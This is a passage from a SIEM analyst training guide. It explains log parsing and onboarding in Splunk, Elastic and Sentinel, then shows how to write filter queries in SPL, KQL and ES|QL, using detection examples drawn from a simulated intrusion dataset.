### Splunk: `props.conf` and `transforms.conf` line by line

Our Windows JSON sourcetype:

```ini
[novatech:winsec]
SHOULD_LINEMERGE = false              # each line is its own event (don't merge lines)
LINE_BREAKER = ([\r\n]+)              # break events on newlines (the captured group is discarded)
TIME_PREFIX = "TimeCreated":\s*"      # regex: the timestamp starts right after this text
TIME_FORMAT = %Y-%m-%dT%H:%M:%S.%3NZ  # strptime format (%3N = milliseconds)
MAX_TIMESTAMP_LOOKAHEAD = 30          # only look 30 characters after TIME_PREFIX
TZ = UTC                              # the time zone of the data
KV_MODE = json                        # SEARCH-time JSON field extraction
TRANSFORMS-host = novatech_json_computer_host   # INDEX-time: rewrite host from the event
FIELDALIAS-cim = TargetUserName AS user IpAddress AS src Computer AS dest   # search-time alias
EVAL-action = case(EventID==4624,"success", EventID==4625,"failure")         # calculated field
```

```ini
# transforms.conf
[novatech_json_computer_host]
REGEX = "Computer":\s*"([^"]+)"      # capture the computer name
FORMAT = host::$1                     # write it as host=...
DEST_KEY = MetaData:Host              # into the event's host metadata
```

**The "Magic 8" props settings** (Splunk best practice for every sourcetype; interviewers love this):

1. `SHOULD_LINEMERGE` (false)
2. `LINE_BREAKER`
3. `TIME_PREFIX`
4. `TIME_FORMAT`
5. `MAX_TIMESTAMP_LOOKAHEAD`
6. `TRUNCATE` (max event length, default 10000)
7. `EVENT_BREAKER_ENABLE` (UF load balancing on event boundaries)
8. `EVENT_BREAKER`

Set them explicitly. Leaving Splunk to guess is slower and error-prone.

**Index-time vs search-time settings in props.conf:**

| Index-time (on indexer/HF, needs re-ingest to change) | Search-time (on search head, change anytime) |
|------------------------------------------------------|---------------------------------------------|
| `LINE_BREAKER`, `SHOULD_LINEMERGE`, `TRUNCATE` | `KV_MODE` |
| `TIME_PREFIX`, `TIME_FORMAT`, `TZ` | `EXTRACT-<name>` (inline regex) |
| `TRANSFORMS-<name>` (host/sourcetype/index override, routing, nullQueue) | `REPORT-<name>` (regex in transforms.conf) |
| `SEDCMD-<name>` (masking, e.g. credit card numbers) | `FIELDALIAS-<name>` |
| `INDEXED_EXTRACTIONS` (CSV/JSON/TSV/W3C) | `EVAL-<field>` (calculated fields) |
| | `LOOKUP-<name>` (automatic lookups) |

**Why prefer search-time extraction?** It is flexible (fix a regex and old data is fixed too), saves disk, and does not slow indexing. Use index-time only for things you must have at ingest: correct `host`, routing, masking, dropping noise.

Linux `linux_secure` search-time extractions in our app:

```ini
EXTRACT-ssh  = (?<ssh_result>Failed|Accepted) (?<auth_method>password|publickey) for (?:invalid user )?(?<user>\S+) from (?<src>\S+) port (?<src_port>\d+)
EXTRACT-sudo = sudo(?:\[\d+\])?:\s+(?<sudo_user>\S+) : TTY=\S+ ; PWD=\S+ ; USER=(?<run_as>\S+) ; COMMAND=(?<sudo_command>.+)$
```

`(?<name>...)` is a **named capture group**. Each group becomes a field. The same regex works in `| rex` at search time (Chapter 9).

**Masking with SEDCMD** (for example, hide passwords typed on command lines before they are stored):

```ini
SEDCMD-maskpass = s/-p \S+/-p ********/g
```

**Dropping noise at index time** (saves licence), for example the hourly CRON lines:

```ini
# props.conf                              # transforms.conf
[linux_secure]                            [drop_cron]
TRANSFORMS-null = drop_cron               REGEX = CRON\[\d+\]: pam_unix
                                          DEST_KEY = queue
                                          FORMAT = nullQueue
```

**Helpful UI tools:**

* **Field Extractor (IFX):** in search results, choose *Event Actions → Extract Fields* to build a regex by highlighting text.
* `splunk btool props list linux_secure --debug` shows the final merged config and which file each line came from.

**JSON trap:** don't set both `INDEXED_EXTRACTIONS = json` *and* `KV_MODE = json`, or every field appears **twice** (multivalue). Use one or the other (and if you use indexed extractions, set `KV_MODE = none` and `AUTO_KV_JSON = false` on the search head).

### Elastic: ingest pipelines (and runtime fields)

An **ingest pipeline** is an ordered list of **processors** that runs before a document is stored. Here is one for raw auth.log lines (paste into **Dev Tools**):

```json
PUT _ingest/pipeline/novatech-authlog
{
  "description": "Parse Ubuntu auth.log lines",
  "processors": [
    { "grok": {
        "field": "message",
        "patterns": ["^%{TIMESTAMP_ISO8601:_tmp.ts} %{HOSTNAME:host.name} %{DATA:process.name}(?:\\[%{NUMBER:process.pid:long}\\])?: %{GREEDYDATA:_tmp.msg}$"]
    }},
    { "grok": {
        "field": "_tmp.msg",
        "ignore_failure": true,
        "patterns": ["%{WORD:system.auth.ssh.event} %{WORD:system.auth.ssh.method} for (?:invalid user )?%{USERNAME:user.name} from %{IP:source.ip} port %{NUMBER:source.port:long}"]
    }},
    { "date":   { "field": "_tmp.ts", "formats": ["ISO8601"], "target_field": "@timestamp" } },
    { "set":    { "if": "ctx.system?.auth?.ssh?.event == 'Failed'", "field": "event.outcome", "value": "failure" } },
    { "set":    { "if": "ctx.system?.auth?.ssh?.event == 'Accepted'", "field": "event.outcome", "value": "success" } },
    { "remove": { "field": "_tmp" } }
  ],
  "on_failure": [ { "set": { "field": "error.message", "value": "{{ _ingest.on_failure_message }}" } } ]
}
```

**Test it before using it** with `_simulate`:

```json
POST _ingest/pipeline/novatech-authlog/_simulate
{ "docs": [ { "_source": { "message":
  "2026-03-11T02:24:51.816000+00:00 web-prod-01 sshd[4388]: Accepted password for deploy from 198.51.100.77 port 53321 ssh2" } } ] }
```

Result (`_source` part):

```json
{ "@timestamp": "2026-03-11T02:24:51.816Z",
  "host": { "name": "web-prod-01" },
  "process": { "name": "sshd", "pid": 4388 },
  "system": { "auth": { "ssh": { "event": "Accepted", "method": "password" } } },
  "user": { "name": "deploy" },
  "source": { "ip": "198.51.100.77", "port": 53321 },
  "event": { "outcome": "success" },
  "message": "2026-03-11T02:24:51.816000+00:00 web-prod-01 sshd[4388]: Accepted password for deploy ..." }
```

Use it by setting `?pipeline=novatech-authlog` on `_bulk`, or as the index's `index.default_pipeline` setting.

**Common processors:**

| Processor | Does | Splunk equivalent |
|-----------|------|-------------------|
| `grok` | Regex with named patterns (`%{IP:source.ip}`) | `EXTRACT`/`rex` |
| `dissect` | Split by fixed delimiters (faster than grok) | `DELIMS` |
| `kv` | key=value pairs | `KV_MODE=auto` |
| `csv` | CSV columns | `INDEXED_EXTRACTIONS=csv` |
| `json` | Parse a JSON string | `KV_MODE=json`/`spath` |
| `date` | Set `@timestamp` | `TIME_FORMAT` |
| `rename`, `set`, `remove`, `convert`, `lowercase` | Field management | `FIELDALIAS`, `EVAL-` |
| `geoip`, `user_agent` | Enrichment | `iplocation` |
| `enrich` | Join with an enrich index | automatic lookup |
| `script` (Painless) | Custom logic | `EVAL-` |
| `drop` | Discard the document | nullQueue |

**Grok vs dissect:** `dissect` (`%{ts} %{host} %{prog}: %{msg}`) does no regex, so it is faster, but it only works when the delimiters are fixed. Grok handles variable formats.

**Runtime fields: Elastic's schema-on-read.** In Kibana: **Data view → Add field**. For example, add a `long` field `dns_query_length` to the `novatech-dns` data view:

```painless
if (doc['dns.question.name'].size() > 0) {
  emit(doc['dns.question.name'].value.length());
}
```

It is computed at query time. No reindex is needed, but it is slower than an indexed field. You can also define them in ES|QL with `EVAL` (Chapter 7).

### Sentinel: DCR transformations and parser functions

**Option 1: transform at ingest (DCR transformation).** A KQL query where the input table is always called `source`:

```kql
// keep only interesting Windows events and drop a noisy column (saves cost)
source
| where EventID in (4624, 4625, 4648, 4672, 4688, 4698, 4720, 4728, 1102)
| project-away TokenElevationType
```

```kql
// parse a custom nginx text log into columns at ingest
source
| parse RawData with ClientIP " - - [" * "] \"" Method " " Uri " " * "\" " Status:int " " Bytes:long " \"" * "\" \"" UserAgent "\""
```

Transformations support a **subset** of KQL (`where`, `extend`, `project`, `parse`, `extract`, `iff`, `case` ...). They run once per record at ingest, so they **cannot** use `summarize`, `join`, or other tables.

**Option 2: parse at query time with a saved function (schema-on-read).** This is very common for `Syslog` and custom `_CL` tables. Write the parser once and save it as a **function**:

```kql
// Save as function "NginxAccess" (Sentinel: Logs → Save → Save as function; ADX: see below)
Nginx_CL
| parse RawData with ClientIP:string " - - [" TimeLocal:string "] \"" Method:string " " Uri:string " "
        Protocol:string "\" " Status:int " " Bytes:long " \"" Referer:string "\" \"" UserAgent:string "\""
| extend UriPath = tostring(split(Uri, "?")[0]), UriQuery = tostring(split(Uri, "?")[1])
| project TimeGenerated, Computer, ClientIP, Method, Uri, UriPath, UriQuery, Status, Bytes, Referer, UserAgent
```

In the ADX lab, create it with a control command:

```kql
.create-or-alter function with (folder="Parsers") NginxAccess() {
    Nginx_CL
    | parse RawData with ClientIP:string " - - [" TimeLocal:string "] \"" Method:string " " Uri:string " "
            Protocol:string "\" " Status:int " " Bytes:long " \"" Referer:string "\" \"" UserAgent:string "\""
    | extend UriPath = tostring(split(Uri, "?")[0]), UriQuery = tostring(split(Uri, "?")[1])
    | project TimeGenerated, Computer, ClientIP, Method, Uri, UriPath, UriQuery, Status, Bytes, Referer, UserAgent
}
```

Then `NginxAccess | take 5` works like a table. Create a second one for SSH:

```kql
.create-or-alter function with (folder="Parsers") SshAuth() {
    Syslog
    | where ProcessName == "sshd"
    | extend SshResult = extract(@"^(Failed|Accepted|Invalid)", 1, SyslogMessage),
             AuthMethod = extract(@"(password|publickey) for", 1, SyslogMessage),
             User = extract(@"(?:for|user) (?:invalid user )?(\S+) from", 1, SyslogMessage),
             SrcIP = extract(@"from (\d+\.\d+\.\d+\.\d+)", 1, SyslogMessage),
             SrcPort = toint(extract(@"port (\d+)", 1, SyslogMessage))
    | where isnotempty(SshResult)
    | project TimeGenerated, Computer, SshResult, AuthMethod, User, SrcIP, SrcPort, SyslogMessage
}
```

We use `NginxAccess` and `SshAuth` throughout the guide. **Create both now** in your ADX database (or Sentinel workspace).

**ASIM** works the same way at scale. Microsoft ships parser functions such as `_Im_Authentication` that read `SecurityEvent`, `SigninLogs`, `Syslog` and so on and output **one normalised schema**. One rule then covers every source:

```kql
_Im_Authentication(starttime=ago(1d), eventresult='Failure')
| summarize count() by SrcIpAddr, TargetUsername
```

---

## 5.4 Validate the onboarding

Always check: **count, time, host, fields, latency, duplicates.**

### Splunk

```spl
| tstats count min(_time) as first max(_time) as last where index=* by index, sourcetype, host
| convert ctime(first) ctime(last)
```

```spl
index=linux sourcetype=linux_secure
| eval lag_sec = _indextime - _time            ``` ingest latency ```
| stats count by host, ssh_result
```

| host | ssh_result | count |
|------|-----------|------:|
| db-prod-01 | Accepted | 6 |
| web-prod-01 | Accepted | 8 |
| web-prod-01 | Failed | 165 |

If `ssh_result` is empty for everything, the `EXTRACT-ssh` regex didn't apply. Check the sourcetype name and `btool`.

**Fast field checks:** `index=windows | fieldsummary | table field count distinct_count` or the **Fields sidebar** (click a field to see its top values).

### Elastic

```
GET novatech-linux/_count                                   → {"count": 525}
GET novatech-linux/_mapping/field/source.ip                → "type": "ip"
```

ES|QL check of parsing quality:

```esql
FROM novatech-linux
| STATS events = COUNT(*), with_user = COUNT(user.name), with_ip = COUNT(source.ip) BY host.name
```

| events | with_user | with_ip | host.name |
|-------:|----------:|--------:|-----------|
| 405 | 291 | 279 | web-prod-01 |
| 120 | 12 | 6 | db-prod-01 |

(`COUNT(field)` counts only documents where the field exists. CRON lines legitimately have no IP.)

Also use **Discover → field list → "Visualize"/top values**, and watch for `_grokparsefailure` / `error.message` fields.

### Sentinel / ADX

```kql
union withsource=Table SecurityEvent, Syslog, CommonSecurityLog, DnsEvents, SigninLogs
| summarize Rows = count(), First = min(TimeGenerated), Last = max(TimeGenerated) by Table
```

```kql
SshAuth
| summarize count() by Computer, SshResult
```

| Computer | SshResult | count_ |
|----------|-----------|-------:|
| db-prod-01 | Accepted | 6 |
| web-prod-01 | Accepted | 8 |
| web-prod-01 | Failed | 165 |
| web-prod-01 | Invalid | 106 |

In real Sentinel, also check **ingestion delay** and **cost**:

```kql
SecurityEvent
| extend IngestDelay = ingestion_time() - TimeGenerated
| summarize avg(IngestDelay), max(IngestDelay) by bin(TimeGenerated, 1h)

Usage                                   // billable volume per table, last 30 days
| where TimeGenerated > ago(30d) and IsBillable == true
| summarize GB = sum(Quantity) / 1024 by DataType
| order by GB desc
```

---

## 5.5 Common onboarding problems (interview favourites)

| Symptom | Likely cause | Fix (Splunk / Elastic / Sentinel) |
|---------|-------------|-----------------------------------|
| Events have the **wrong time** (in the future, or 5:30 h off) | Wrong/missing **time zone**. Syslog RFC 3164 has no year and no TZ | `TZ` in props / `timezone` option in the `date` processor / fix in the DCR or at the source |
| Events show **ingest time** instead of event time | Timestamp not recognised | `TIME_PREFIX`/`TIME_FORMAT` / `date` processor formats / set `TimeGenerated` in the DCR transform |
| **Multiline** events split (Java stack traces) or many events merged into one | Line breaking | `LINE_BREAKER`/`SHOULD_LINEMERGE` / Filebeat `multiline` / AMA custom log record delimiter |
| Fields missing | Extraction not applied / wrong sourcetype | btool, IFX / `_simulate` / test the `parse` in a query |
| **Duplicate** events | File re-read (rotated or copied), two inputs, or JSON double extraction | `crcSalt`, check inputs, `KV_MODE` / unique `_id` / DCR duplicates |
| `host` is the collector, not the real device | Syslog relay | Host override transform / `host.name` from the message / `Computer` vs `HostName` |
| Data stops arriving | Agent stopped, certs, network, licence/quota | `index=_internal` (forwarder `metrics.log`) / Fleet agent status / `Heartbeat` table and the DCR health |
| Mapping conflict (Elastic) | Same field as `keyword` in one index and `long` in another | Fix the template, reindex |
| Costs exploding (Sentinel) | Noisy table on the Analytics plan | DCR filtering, Basic/Auxiliary plan, drop columns |

### Remember it

| Task | Splunk | Elastic | Sentinel |
|------|--------|---------|----------|
| Create a container | `indexes.conf` / Settings → Indexes | Index template / data stream | Table (connector or `_CL`) |
| Label the format | sourcetype | `event.dataset` / integration | Table |
| Collect a file | `[monitor://]` in inputs.conf | Agent/Filebeat input | AMA custom text log + DCR |
| HTTP push | HEC | `_bulk` API | Logs Ingestion API (DCE + DCR) |
| Parse at ingest | `TRANSFORMS-`, `INDEXED_EXTRACTIONS` | Ingest pipeline (grok/dissect/kv/date) | DCR transformation (KQL) |
| Parse at search | `EXTRACT-`, `REPORT-`, `KV_MODE`, `rex` | Runtime fields, ES\|QL `GROK`/`DISSECT` | `parse`/`extract` + saved functions (ASIM) |
| Drop noise | nullQueue | `drop` processor | `where` in the DCR transform |
| Mask data | `SEDCMD` | `gsub`/`redact` processor | `extend`/`replace_regex` in the DCR |
| Validate | `tstats`, `fieldsummary`, btool | `_count`, `_mapping`, `_simulate` | `summarize count()`, `ingestion_time()`, `Usage` |


<div style="page-break-before: always"></div>

# Chapter 6 — Search Basics: Filtering Events

Every investigation starts the same way: **pick the data, filter it, look at it.** This chapter covers filtering in every language. The next chapters add shaping, counting, parsing and joining.

> Set the time range to **2026-03-10 00:00 → 2026-03-12 00:00 UTC** (Splunk / Kibana time picker) before running these. In ADX no time filter is needed.

---

## 6.1 The shape of a query

All the "piped" languages work the same way: **data flows left to right through commands, like a Linux pipeline** (`cat | grep | sort | uniq -c`).

```
SPL      index=windows EventID=4625        | stats count by IpAddress      | sort -count
          └──── search (filter) ─────┘       └─ transform ──────────┘      └─ order ─┘

ES|QL    FROM novatech-windows | WHERE event.code == "4625" | STATS count = COUNT(*) BY source.ip | SORT count DESC

KQL      SecurityEvent | where EventID == 4625 | summarize count() by IpAddress | sort by count_ desc
```

**Kibana KQL** and **Lucene** are not piped. They are **filters only** (the search bar). They answer "which documents?". Counting and charting are done in the UI (Discover, Lens) or in ES|QL.

| Part | SPL | ES\|QL | KQL (Kusto) | Kibana KQL |
|------|-----|-------|-------------|------------|
| Choose data | `index=... sourcetype=...` | `FROM index-pattern` | `TableName` | Data view (dropdown) |
| Filter | the first `search` (implicit) or `\| search` / `\| where` | `\| WHERE` | `\| where` | the whole query |
| Pipe | `\|` | `\|` | `\|` | — |
| Comments | ` ```comment``` ` | `// comment` | `// comment` | — |
| Case of commands | lowercase | UPPERCASE by convention (case-insensitive) | lowercase (case-sensitive!) | `and`/`or`/`not` any case |

> **KQL (Kusto) is case-sensitive for everything**: table names, column names, operators and functions. `securityevent` ≠ `SecurityEvent`, and `Where` is an error. SPL commands are case-insensitive, but **field names are case-sensitive** in SPL too (`EventID` ≠ `eventid`).

---

## 6.2 Choose the data source

**Splunk:** always start with `index=` (and ideally `sourcetype=`). That is the biggest performance win.

```spl
index=windows sourcetype=novatech:winsec
```

**Elastic:** choose a data view (Kibana KQL) or `FROM` (ES|QL). Wildcards and lists work:

```esql
FROM novatech-windows, novatech-sysmon
FROM novatech-*
```

**Sentinel:** name the table. To search several tables use `union`, or `search` across all of them (slow, for hunting only):

```kql
SecurityEvent
union SecurityEvent, Sysmon_CL
search "198.51.100.77"          // every table, every column (slow!)
```

---

## 6.3 Free-text search

**Question: find every "Failed password" SSH line.**

**Splunk** (searches the raw text; quotes make it a phrase):

```spl
index=linux "Failed password"
```

**Elastic, Kibana KQL** (`message` is a `text` field, so the phrase is matched on words):

```
message : "Failed password"
```

**Elastic, ES|QL**

```esql
FROM novatech-linux
| WHERE message LIKE "Failed password*"
| STATS failed = COUNT(*)
```

**Sentinel / KQL**

```kql
Syslog
| where SyslogMessage startswith "Failed password"
| count
```

**Result: 165 events** in all of them.

**Free text without a field name:**

* SPL `index=linux deploy` matches the word anywhere in `_raw`.
* Kibana KQL `deploy` (no field) searches all fields.
* KQL `Syslog | where * has "deploy"` or `search in (Syslog) "deploy"`.

> **KQL string operators: know `has` vs `contains`.** `has` matches a **whole term** and uses the term index, so it is **fast**. `contains` matches **any substring**, so it is slower. `"Failed password for root" has "pass"` → **false**. `contains "pass"` → **true**. Prefer `has`, `has_any`, `startswith`. Case-sensitive versions end in `_cs` (`has_cs`, `contains_cs`). All of these are **case-insensitive** by default.

---

## 6.4 Field = value

**Question: failed Windows logons (4625).**

```spl
index=windows sourcetype=novatech:winsec EventID=4625
```

```
event.code : "4625"                                    ← Kibana KQL
event.code:4625                                        ← Lucene
```

```esql
FROM novatech-windows | WHERE event.code == "4625"
```

```kql
SecurityEvent | where EventID == 4625
```

**Result: 64 events.**

Note the **types**: in ECS `event.code` is a **keyword (string)**, so ES|QL needs `"4625"` in quotes. In Sentinel, `EventID` is an **int**, so you write `4625` without quotes. SPL does not care.

---

## 6.5 Boolean logic: AND, OR, NOT

**Question: successful logons by `admin.it` that did NOT come from Rahul's workstation (10.10.2.22).** (A privileged account used from an unusual host is classic lateral movement.)

```spl
index=windows sourcetype=novatech:winsec EventID=4624 TargetUserName="admin.it" NOT IpAddress="10.10.2.22"
| table _time host TargetUserName IpAddress LogonType AuthenticationPackageName
```

```
event.code : "4624" and user.name : "admin.it" and not source.ip : "10.10.2.22"       ← Kibana KQL
```

```esql
FROM novatech-windows
| WHERE event.code == "4624" AND user.name == "admin.it" AND source.ip != TO_IP("10.10.2.22")
| KEEP @timestamp, host.name, user.name, source.ip, winlog.event_data.LogonType, winlog.event_data.AuthenticationPackageName
```

```kql
SecurityEvent
| where EventID == 4624 and TargetUserName == "admin.it" and IpAddress != "10.10.2.22"
| project TimeGenerated, Computer, TargetUserName, IpAddress, LogonType, AuthenticationPackageName
```

**Result:**

| Time (UTC) | Host | User | Source IP | LogonType | Auth |
|-----------|------|------|-----------|-----------|------|
| 2026-03-11 10:30:05 | WIN-FS01 | admin.it | **10.10.2.21** | 3 | **NTLM** |
| 2026-03-11 10:41:10 | WIN-DC01 | admin.it | **10.10.2.21** | 3 | **NTLM** |

Two red flags: the admin account came from **Anita's** workstation, and it used **NTLM** where normal admin logons use Kerberos. That points to pass-the-hash or PsExec with a typed password.

### Operator rules you must know

| | SPL | Kibana KQL | ES\|QL | KQL (Kusto) |
|-|-----|-----------|--------|-------------|
| AND | space or `AND` | `and` | `AND` | `and` |
| OR | `OR` (**must be uppercase**) | `or` | `OR` | `or` |
| NOT | `NOT` / `!=` | `not` | `NOT` / `!=` | `not()` / `!=` / `!has` / `!in` |
| Grouping | `( )` | `( )` | `( )` | `( )` |

**SPL gotcha 1: `NOT field=x` vs `field!=x`**

* `NOT IpAddress="10.10.2.22"` returns events where IpAddress is anything else **or missing**.
* `IpAddress!="10.10.2.22"` returns only events that **have** an IpAddress that is not 10.10.2.22.

**SPL gotcha 2: precedence in the search command.** `NOT` is evaluated first, then `OR`, then `AND`. So `a b OR c` means `a AND (b OR c)`. Always use brackets. In `| where`, normal rules apply (AND before OR).

**KQL gotcha:** `not` is a function: `where not(TargetUserName startswith "admin")`.

---

## 6.6 Wildcards and "starts with"

**Question: failed logons for any user name starting with "admin".**

```spl
index=windows sourcetype=novatech:winsec EventID=4625 TargetUserName=admin*
| stats count by TargetUserName
```

```
event.code : "4625" and user.name : admin*                                    ← Kibana KQL
```

```esql
FROM novatech-windows
| WHERE event.code == "4625" AND user.name LIKE "admin*"
| STATS count = COUNT(*) BY user.name
```

```kql
SecurityEvent
| where EventID == 4625 and TargetUserName startswith "admin"
| summarize count() by TargetUserName
```

| user | count |
|------|------:|
| admin | 10 |
| administrator | 10 |

**Wildcard rules**

| | Trailing `admin*` | Leading `*admin` | Single character |
|-|-------------------|------------------|------------------|
| SPL | Fast | Works but slow (avoid) | — (use `like(f,"adm_n")` in `where`) |
| Kibana KQL | Fast | Works on keyword, slow (can be disabled) | — |
| Lucene | `admin*` | `*admin` | `adm?n` |
| ES\|QL | `LIKE "admin*"` | `LIKE "*admin"` | `LIKE "adm?n"` |
| KQL | `startswith "admin"` | `endswith "admin"` | `matches regex "^adm.n$"` |

---

## 6.7 Comparison and ranges

**Question: firewall sessions that sent more than 100 MB.**

```spl
index=network sourcetype=novatech:fw bytes_out>100000000
| table _time src_ip dst_ip dst_port bytes_out
```

```
source.bytes > 100000000                                                     ← Kibana KQL
source.bytes:>100000000          or         source.bytes:[100000000 TO *]   ← Lucene
```

```esql
FROM novatech-firewall | WHERE source.bytes > 100000000
| KEEP @timestamp, source.ip, destination.ip, destination.port, source.bytes
```

```kql
CommonSecurityLog
| where SentBytes > 100000000
| project TimeGenerated, SourceIP, DestinationIP, DestinationPort, SentBytes
```

**Result: 12 sessions**, all `10.10.2.21 → 192.0.2.80:443`, about 150 MB each. This is the exfiltration.

Comparison operators are the same everywhere: `=` / `==`, `!=`, `<`, `<=`, `>`, `>=`. Range ("between"):

* SPL `bytes_out>=1000 bytes_out<=5000`
* Lucene `[1000 TO 5000]`
* KQL `between (1000 .. 5000)`
* ES|QL `source.bytes >= 1000 AND source.bytes <= 5000`

---

## 6.8 Lists: IN

**Question: show all account-management and log-clearing events (4720, 4728, 4732, 1102).**

```spl
index=windows sourcetype=novatech:winsec EventID IN (4720, 4728, 4732, 1102)
| table _time host EventID SubjectUserName TargetUserName MemberName
```

```
event.code : (4720 or 4728 or 4732 or 1102)                                  ← Kibana KQL
```

```esql
FROM novatech-windows | WHERE event.code IN ("4720", "4728", "4732", "1102")
| KEEP @timestamp, host.name, event.code, user.name, winlog.event_data.TargetUserName, winlog.event_data.MemberName
```

```kql
SecurityEvent
| where EventID in (4720, 4728, 4732, 1102)
| project TimeGenerated, Computer, EventID, SubjectUserName, TargetUserName, MemberName
```

| Time | Host | EventID | By | Target | Member |
|------|------|---------|----|--------|--------|
| 03-10 05:10:12 | WIN-DC01 | 4720 | admin.it | new.joiner | |
| 03-10 05:10:53 | WIN-DC01 | 4728 | admin.it | Finance-Users | CN=new.joiner,... |
| 03-11 10:42:30 | WIN-DC01 | 4720 | admin.it | **helpdesk.temp** | |
| 03-11 10:42:55 | WIN-DC01 | 4728 | admin.it | **Domain Admins** | CN=helpdesk.temp,... |
| 03-11 11:52:03 | WIN-FS01 | **1102** | admin.it | | |

Same actor, same event IDs, but day 1 is a normal onboarding and day 2 is an attacker making a **Domain Admin**. **Context (which group?) decides the verdict.**

KQL also has `in~` (case-insensitive), `!in`, `has_any (...)` and `has_all (...)`.

---

## 6.9 IP ranges (CIDR)

**Question: any traffic to the `192.0.2.0/24` network.**

```spl
index=network sourcetype=novatech:fw dst_ip="192.0.2.0/24"
| stats count by dst_ip, dst_port, action
```

(`search` understands CIDR directly. Inside `where` use `cidrmatch("192.0.2.0/24", dst_ip)`.)

```
destination.ip : "192.0.2.0/24"                                              ← Kibana KQL (needs ip type)
```

```esql
FROM novatech-firewall
| WHERE CIDR_MATCH(destination.ip, "192.0.2.0/24")
| STATS count = COUNT(*) BY destination.ip, destination.port, event.action
```

```kql
CommonSecurityLog
| where ipv4_is_in_range(DestinationIP, "192.0.2.0/24")
| summarize count() by DestinationIP, DestinationPort, DeviceAction
```

| dst | port | action | count |
|-----|------|--------|------:|
| 192.0.2.50 | 443 | allow | 165 |
| 192.0.2.80 | 443 | allow | 12 |
| 192.0.2.50 | 80 | allow | 2 |
| 192.0.2.66 | 4444 | deny | 5 |

**Total 184.** Useful KQL extras: `ipv4_is_private(IP)`, `ipv4_is_match()`, and `ipv6_is_match()`.

---

## 6.10 Field exists / is empty

| | Exists | Missing / empty |
|-|--------|-----------------|
| SPL | `CommandLine=*` | `NOT CommandLine=*` / `where isnull(CommandLine)` |
| Kibana KQL | `process.command_line : *` | `not process.command_line : *` |
| Lucene | `_exists_:process.command_line` | `NOT _exists_:process.command_line` |
| ES\|QL | `WHERE process.command_line IS NOT NULL` | `IS NULL` |
| KQL | `where isnotempty(CommandLine)` | `isempty()` (empty string **or** null), `isnull()` (null only) |

---

## 6.11 Case sensitivity

| | Field names | Values in a search/filter |
|-|-------------|---------------------------|
| SPL `search` | Case-sensitive | **Case-insensitive** (`TargetUserName=ADMIN.IT` matches) |
| SPL `where` | Case-sensitive | **Case-sensitive** (use `lower()` or `like()`) |
| Kibana KQL on `keyword` | Case-sensitive | **Case-sensitive** (unless the field has a normalizer) |
| Kibana KQL on `text` | | Case-insensitive (analysed) |
| ES\|QL | Case-sensitive | `==` sensitive. Use `TO_LOWER(x) == "..."` |
| KQL | Case-sensitive | `==` sensitive, **`=~` insensitive**, `has`/`contains`/`startswith` insensitive, `*_cs` sensitive |

Example: count PowerShell process creations whatever the case:

```spl
index=windows sourcetype=novatech:winsec EventID=4688 NewProcessName="*\\powershell.exe"
```

```kql
SecurityEvent | where EventID == 4688 and Process =~ "PowerShell.exe" | count      // → 6
```

```esql
FROM novatech-windows | WHERE TO_LOWER(process.name) == "powershell.exe" | STATS COUNT(*)   // → 6
```

**Result: 6.** Four are Rahul's `disk_report.ps1` (benign), one is Anita's encoded command, and one is the `Compress-Archive` on WIN-FS01.

---

## 6.12 Time ranges inside the query

| Need | SPL | Kibana | ES\|QL | KQL |
|------|-----|--------|-------|-----|
| Last 24 h | `earliest=-24h` | Time picker "Last 24 hours" | `WHERE @timestamp > NOW() - 24 hours` | `where TimeGenerated > ago(24h)` |
| Yesterday (whole day) | `earliest=-1d@d latest=@d` | "Yesterday" | `WHERE @timestamp >= DATE_TRUNC(1 day, NOW()) - 1 day AND @timestamp < DATE_TRUNC(1 day, NOW())` | `where TimeGenerated between (startofday(ago(1d)) .. startofday(now()))` |
| Absolute | `earliest="03/11/2026:00:00:00" latest="03/12/2026:00:00:00"` | Absolute tab | `WHERE @timestamp >= TO_DATETIME("2026-03-11T00:00:00Z")` | `where TimeGenerated between (datetime(2026-03-11) .. datetime(2026-03-12))` |
| Last 15 min | `earliest=-15m` | "Last 15 minutes" | `NOW() - 15 minutes` | `ago(15m)` |

Splunk's `@` **snaps** to a unit: `-1d@d` = "go back one day, then round down to midnight". `@h` = top of the hour, `@w1` = Monday.

**Example: failed logons per day.**

```kql
SecurityEvent
| where EventID == 4625
| summarize count() by Day = startofday(TimeGenerated)
```

| Day | count |
|-----|------:|
| 2026-03-10 | 63 |
| 2026-03-11 | 1 |

> Always put the **time filter first** (KQL) and set the **narrowest time range** (all SIEMs). Time is the main index in every SIEM. Filtering by time skips whole buckets, shards or partitions.

---

## 6.13 Practice

Write each in all three languages before checking:

1. All Sysmon events with EventID 10 (process access). *(Answer: 1)*
2. Firewall `deny` events to port 4444. *(Answer: 5)*
3. nginx requests with status 403. *(Splunk `index=web status=403`. Answer: 3)*
4. Entra ID sign-ins that were **not** successful. *(SPL `index=cloud ResultType!=0`, KQL `SigninLogs | where ResultType != "0"`. Answer: 28)*
5. Linux lines from `useradd` or `usermod`. *(Answer: 2)*

### Remember it

| Task | SPL | Kibana KQL | ES\|QL | KQL (Kusto) |
|------|-----|-----------|-------|-------------|
| Equals | `f=v` | `f : v` | `f == "v"` | `f == "v"` |
| Not equals | `f!=v` / `NOT f=v` | `not f : v` | `f != "v"` | `f != "v"` |
| Case-insensitive equals | (default in search) | — | `TO_LOWER(f) == "v"` | `f =~ "v"` |
| Contains word | `"word"` | `f : word` (text) | `f LIKE "*word*"` | `f has "word"` |
| Substring | `f=*sub*` | `f : *sub*` | `LIKE "*sub*"` | `contains "sub"` |
| Starts with | `f=abc*` | `f : abc*` | `LIKE "abc*"` | `startswith "abc"` |
| Regex | `\| regex f="^a.c"` | Lucene `f:/a.c/` | `RLIKE "a.c"` | `matches regex "a.c"` |
| In list | `f IN (a,b)` | `f : (a or b)` | `f IN ("a","b")` | `f in ("a","b")` |
| Range | `f>1 f<9` | `f > 1 and f < 9` | `f > 1 AND f < 9` | `f between (1 .. 9)` |
| CIDR | `f="10.0.0.0/8"` | `f : "10.0.0.0/8"` | `CIDR_MATCH(f, "10.0.0.0/8")` | `ipv4_is_in_range(f, "10.0.0.0/8")` |
| Exists | `f=*` | `f : *` | `f IS NOT NULL` | `isnotempty(f)` |


<div style="page-break-before: always"></div>

# Chapter 7 — Selecting and Shaping Results

Raw events are noisy. Analysts **pick the columns that matter, rename them, compute new ones, sort, limit and de-duplicate**. This chapter is the "SELECT … ORDER BY … LIMIT" of SIEM languages.

| Need | SPL | ES\|QL | KQL (Kusto) | Kibana Discover |
|------|-----|-------|-------------|-----------------|
| Choose columns | `table a b c` / `fields a b` | `KEEP a, b, c` | `project a, b, c` | Add field as column |
